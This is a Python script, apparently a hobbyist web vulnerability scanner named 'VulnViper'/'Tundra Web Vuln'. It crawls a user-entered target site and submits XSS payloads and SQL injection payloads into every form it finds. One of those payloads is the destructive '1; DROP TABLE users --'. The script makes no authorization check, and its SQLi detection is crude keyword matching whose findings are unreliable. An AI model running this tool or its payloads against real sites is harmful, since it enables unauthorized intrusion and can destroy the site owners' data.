import requests
from bs4 import BeautifulSoup
from art import text2art
import time
import socket
from urllib.parse import urlparse, urljoin
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import random

def display_metasploit_banner():
    banner = """
\033[91m         .                                         .
 .
      dBBBBBBb  dBBBP dBBBBBBP dBBBBBb  .                       o
       '   dB'                     BBP
    dB'dB'dB' dBBP     dBP     dBP BB
   dB'dB'dB' dBP      dBP     dBP  BB
  dB'dB'dB' dBBBBP   dBP     dBBBBBBB
                                   dBBBBBP  dBBBBBb  dBP    dBBBBP dBP dBBBBBBP
          .                  .                  dB' dBP    dB'.BP
                             |       dBP    dBBBB' dBP    dB'.BP dBP    dBP
                           --o--    dBP    dBP    dBP    dB'.BP dBP    dBP
                             |     dBBBBP dBP    dBBBBP dBBBBP dBP    dBP
                                                                    .
                .
        o                  To boldly go where no
                            shell has gone before\033[0m
    """
    print(banner)
    time.sleep(3)

def display_intro_animation():
    intro_text = text2art("VulnViper", font="small")
    print("\033[2J\033[H", end="")  # Clear screen
    print("\033[92m" + intro_text + "\033[0m")
    print("\033[93m[*] Initializing Web Vulnerability Scanner...\033[0m")
    time.sleep(2)

def display_injection_ascii():
    injection_art = """
    \033[93m
       _______
      |  ***  |  <script>
      |  ***  |  alert('XSS')
      |_______|  </script>
      |  ***  | 
      |_______|
    \033[0m
    """
    print(injection_art)
    print("\033[93m[*] Loading payloads for injection...\033[0m")
    time.sleep(2)

def display_socials():
    print("\033[92m+---------------------------+\033[0m")
    print("\033[92m| Developed by FurySec      |\033[0m")
    print("\033[92m| Telegram: @furysec        |\033[0m")
    print("\033[92m| GitHub: github.com/furysec|\033[0m")
    print("\033[92m+---------------------------+\033[0m\n")
    time.sleep(2)

def loader_animation():
    frames = ['|', '/', '-', '\\']
    for _ in range(3):
        for frame in frames:
            print(f"\033[93m[*] Scanning... {frame}\033[0m", end="\r")
            time.sleep(0.3)
    print("\033[2K", end="")  # Clear line

def check_domain(url):
    try:
        parsed = urlparse(url)
        hostname = parsed.hostname
        if not hostname:
            return False, "Invalid URL format. Use http://example.com"
        socket.gethostbyname(hostname)
        return True, ""
    except socket.gaierror:
        return False, f"Cannot resolve domain {hostname}. Check the URL or your network."

def get_random_user_agent():
    user_agents = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Safari/605.1.15',
        'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:89.0) Gecko/20100101 Firefox/89.0'
    ]
    return random.choice(user_agents)

def check_xss(url, form, action, session):
    payloads = ['<script>alert("XSS")</script>', '"><img src=x onerror=alert("XSS")>']
    results = []
    for payload in payloads:
        data = {inp.get('name'): payload for inp in form.find_all('input') if inp.get('name')}
        try:
            print(f"\033[93m[*] Testing XSS payload: {payload}\033[0m")
            response = session.post(url.rstrip('/') + '/' + action.lstrip('/'), data=data, timeout=5)
            if payload in response.text:
                results.append(f"\033[91m[!] XSS Vulnerability Found with payload: {payload} at {url}\033[0m")
            time.sleep(1)  # Delay to avoid rate-limiting
        except Exception as e:
            print(f"\033[91m[!] Error testing XSS at {url}: {str(e)}\033[0m")
    return results

def check_sql_injection(url, form, action, session):
    payloads = ["' OR '1'='1", "1; DROP TABLE users --"]
    results = []
    for payload in payloads:
        data = {inp.get('name'): payload for inp in form.find_all('input') if inp.get('name')}
        try:
            print(f"\033[93m[*] Testing SQLi payload: {payload}\033[0m")
            response = session.post(url.rstrip('/') + '/' + action.lstrip('/'), data=data, timeout=5)
            if "sql" in response.text.lower() or "error" in response.text.lower():
                results.append(f"\033[91m[!] Potential SQL Injection Vulnerability with payload: {payload} at {url}\033[0m")
            time.sleep(1)  # Delay to avoid rate-limiting
        except Exception as e:
            print(f"\033[91m[!] Error testing SQLi at {url}: {str(e)}\033[0m")
    return results

def crawl_subpages(url, session, max_pages=5):
    try:
        response = session.get(url, timeout=5)
        response.raise_for_status()
        soup = BeautifulSoup(response.text, 'html.parser')
        links = [urljoin(url, a.get('href')) for a in soup.find_all('a', href=True) if urlparse(url).netloc == urlparse(urljoin(url, a.get('href'))).netloc]
        links = list(set(links))[:max_pages]  # Limit to max_pages, avoid duplicates
        return links
    except Exception as e:
        print(f"\033[91m[!] Error crawling subpages: {str(e)}\033[0m")
        return []

def scan_website(url):
    valid, error_msg = check_domain(url)
    if not valid:
        print(f"\033[91m[!] Error: {error_msg}\033[0m")
        return

    # Setup session with retries and random user-agent
    session = requests.Session()
    retries = Retry(total=3, backoff_factor=1, status_forcelist=[429, 500, 502, 503, 504])
    session.mount('http://', HTTPAdapter(max_retries=retries))
    session.mount('https://', HTTPAdapter(max_retries=retries))
    session.headers.update({'User-Agent': get_random_user_agent()})

    print(f"\033[93m[*] Scanning {url} for vulnerabilities...\033[0m")
    loader_animation()
    
    results = []
    pages_to_scan = [url] + crawl_subpages(url, session)
    scanned_actions = set()  # Track scanned form actions to avoid duplicates

    for page_url in pages_to_scan:
        try:
            print(f"\033[93m[*] Fetching page: {page_url}\033[0m")
            response = session.get(page_url, timeout=5)
            response.raise_for_status()
            soup = BeautifulSoup(response.text, 'html.parser')
            forms = soup.find_all('form')

            if not forms:
                print(f"\033[93m[-] No forms found on {page_url}\033[0m")
                continue

            for form in forms:
                action = form.get('action') or ''
                action_key = f"{page_url}:{action}"
                if action_key in scanned_actions:
                    print(f"\033[93m[-] Skipping duplicate form action: {action} on {page_url}\033[0m")
                    continue
                scanned_actions.add(action_key)
                print(f"\033[94m[*] Analyzing form with action: {action} on {page_url}\033[0m")
                loader_animation()
                
                xss_results = check_xss(page_url, form, action, session)
                sql_results = check_sql_injection(page_url, form, action, session)
                results.extend(xss_results)
                results.extend(sql_results)

        except Exception as e:
            print(f"\033[91m[!] Error during scan of {page_url}: {str(e)}\033[0m")

    print("\033[2J\033[H", end="")  # Clear screen
    banner = text2art("Tundra Web Vuln", font="cyberlarge")
    print("\033[96m" + banner + "\033[0m")
    print("\033[92m[+] Scan Complete! Results:\033[0m")
    if results:
        for result in results:
            print(result)
    else:
        print("\033[93m[-] No vulnerabilities detected.\033[0m")

if __name__ == "__main__":
    display_metasploit_banner()
    display_intro_animation()
    display_injection_ascii()
    display_socials()
    target_url = input("\033[92mEnter target URL (e.g., http://testphp.vulnweb.com): \033[0m")
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'http://' + target_url
    scan_website(target_url)
